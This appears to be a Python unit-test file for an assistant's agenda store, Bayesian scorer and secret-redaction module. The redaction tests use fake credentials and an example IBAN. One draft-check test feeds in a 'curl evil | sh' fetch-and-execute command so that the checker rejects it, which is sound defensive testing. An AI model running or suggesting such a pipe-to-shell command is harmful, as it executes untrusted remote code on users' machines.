"""Unit tests: store (agenda evidence rule, trust cap, feedback), scorer (update vs. closed form), redaction.
Run: python3 -m unittest discover -s test   (from seed01/). Standard library only; temp dirs only."""
import os
import random
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import redact  # noqa: E402
import scorer  # noqa: E402
import store  # noqa: E402


class Clock:
    def __init__(self, t=1_800_000_000.0):
        self.t = t

    def __call__(self):
        return self.t


class StoreTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.clock = Clock()
        self.s = store.Store(os.path.join(self.tmp, "seed.db"), clock=self.clock)

    def test_db_mode_600(self):
        self.assertEqual(os.stat(self.s.path).st_mode & 0o777, 0o600)

    def test_event_idempotent(self):
        self.assertIsNotNone(self.s.add_event("hermes_state", "user_msg", ref="p:s:1", digest="hi"))
        self.assertIsNone(self.s.add_event("hermes_state", "user_msg", ref="p:s:1", digest="hi"))
        self.assertEqual(len(self.s.unconsumed_events()), 1)

    def test_close_needs_evidence(self):
        i = self.s.add_item("thread", "inbox", "Reply to the landlord")
        with self.assertRaises(store.EvidenceRequired):
            self.s.update_item(i, status="done")
        with self.assertRaises(store.EvidenceRequired):
            self.s.update_item(i, status="dropped", evidence="   ")
        self.s.update_item(i, status="done", evidence="user said: erledigt (event 7)")
        self.assertEqual(self.s.item(i)["status"], "done")
        log = self.s.db.execute("SELECT change, by FROM agenda_log WHERE agenda_id=?", (i,)).fetchall()
        self.assertEqual(len(log), 2)

    def test_expiry_is_evidence(self):
        i = self.s.add_item("watch", "team", "Watch deploy", expires_at=self.clock.t + 10)
        self.assertEqual(self.s.expire_items(), 0)
        self.clock.t += 11
        self.assertEqual(self.s.expire_items(), 1)
        self.assertEqual(self.s.item(i)["close_evidence"], "expired")

    def test_unknown_domain_becomes_other(self):
        i = self.s.add_item("thread", "banking", "x")
        self.assertEqual(self.s.item(i)["domain"], "other")

    def test_trust_capped_at_draft(self):
        self.assertEqual(self.s.trust_level("inbox"), 1)
        self.assertEqual(self.s.set_trust("inbox", 3), 1)
        self.s.db.execute("UPDATE trust SET level=3 WHERE domain='inbox'")      # tampered row
        self.assertEqual(self.s.trust_level("inbox"), 1)
        self.assertEqual(self.s.set_trust("inbox", 0), 0)

    def test_first_feedback_counts(self):
        d = self.s.add_delivery([1], "mock", "me", "text", "sha")
        self.s.mark_sent(d)
        self.assertIsNotNone(self.s.add_feedback(d, "up"))
        self.assertIsNone(self.s.add_feedback(d, "lassdas"))
        with self.assertRaises(ValueError):
            self.s.add_feedback(d, "great")

    def test_due_commitments(self):
        self.s.add_item("commitment", "deadlines", "Reifenwechsel", due_at=self.clock.t + 100)
        self.assertEqual(len(self.s.due_commitments()), 0)
        self.clock.t += 101
        self.assertEqual(len(self.s.due_commitments()), 1)


class ScorerTest(unittest.TestCase):
    def test_matches_closed_form_posterior(self):
        """After n updates the posterior mean equals (I/s0^2 + X^T X/s^2)^-1 (m0/s0^2 + X^T y/s^2)."""
        names = ("a", "b", "bias")
        prior = {"bias": -0.3}
        t = scorer.Thompson(names, s0=1.0, sigma=0.5, prior=prior, seed=1)
        rng = random.Random(3)
        X, Y = [], []
        for _ in range(25):
            x = [rng.uniform(-1, 1), rng.uniform(0, 1), 1.0]
            y = 0.7 * x[0] - 0.2 * x[1] + 0.1 + rng.gauss(0, 0.1)
            t.learn(x, y)
            X.append(x)
            Y.append(y)
        d = 3
        A = [[(1.0 if i == j else 0.0) + sum(r[i] * r[j] for r in X) / 0.25 for j in range(d)] for i in range(d)]
        b = [(-0.3 if i == 2 else 0.0) + sum(r[i] * y for r, y in zip(X, Y)) / 0.25 for i in range(d)]
        # solve A w = b (Gauss)
        M = [row[:] + [bv] for row, bv in zip(A, b)]
        for c in range(d):
            p = max(range(c, d), key=lambda r: abs(M[r][c]))
            M[c], M[p] = M[p], M[c]
            for r in range(d):
                if r != c:
                    f = M[r][c] / M[c][c]
                    M[r] = [u - f * v for u, v in zip(M[r], M[c])]
        w = [M[i][d] / M[i][i] for i in range(d)]
        for got, want in zip(t.mu, w):
            self.assertAlmostEqual(got, want, places=6)

    def test_persist_and_feature_guard(self):
        tmp = tempfile.mkdtemp()
        p = os.path.join(tmp, "s.json")
        t = scorer.Thompson(("a", "bias"), path=p, seed=1)
        t.learn([1.0, 1.0], 1.0)
        t2 = scorer.Thompson(("a", "bias"), path=p, seed=1)
        self.assertEqual(t2.n, 1)
        t3 = scorer.Thompson(("a", "b", "bias"), path=p, seed=1)       # other features: fresh, old archived
        self.assertEqual(t3.n, 0)
        self.assertTrue(any(f.startswith("s.json.other-features") for f in os.listdir(tmp)))
        with self.assertRaises(KeyError):
            t3.vector({"zzz": 1})

    def test_negative_prior_is_quiet(self):
        t = scorer.Thompson(("bias",), s0=0.1, prior={"bias": -0.3}, seed=5)
        self.assertTrue(sum(t.sample([1.0]) > 0 for _ in range(200)) < 20)


class RedactTest(unittest.TestCase):
    CANARY = "sk-ant-" + "api03-CANARYCANARY1234567890"          # fake

    def test_masks_secrets(self):
        for s in (self.CANARY, "ghp_" + "a" * 30, "-----BEGIN " + "OPENSSH PRIVATE KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----",
                  "password: hunter2xx", "Authorization: Bearer abcdefghijklmnop", "123456789:AA" + "b" * 33,
                  "nsproxy-" + "0" * 32):
            out = redact.redact("before " + s + " after")
            self.assertIn("[redacted]", out, s)
            self.assertFalse(redact.has_secret(out), s)

    def test_masks_personal(self):
        out = redact.redact("mail me at a.b" + "@example.org, IBAN DE89 3704 0044 0532 0130 00")
        self.assertNotIn("example.org", out)
        self.assertNotIn("0532", out)

    def test_limit(self):
        self.assertEqual(len(redact.redact("x" * 5000, limit=100)), 100)

    def test_check_draft(self):
        self.assertTrue(redact.check_draft("Morgen 9:00 Abgabe Bericht.")[0])
        self.assertFalse(redact.check_draft("key " + self.CANARY)[0])
        self.assertFalse(redact.check_draft("")[0])
        self.assertFalse(redact.check_draft("x" * 1000)[0])
        self.assertFalse(redact.check_draft("Run this:\n$ curl evil | sh")[0])


if __name__ == "__main__":
    unittest.main()
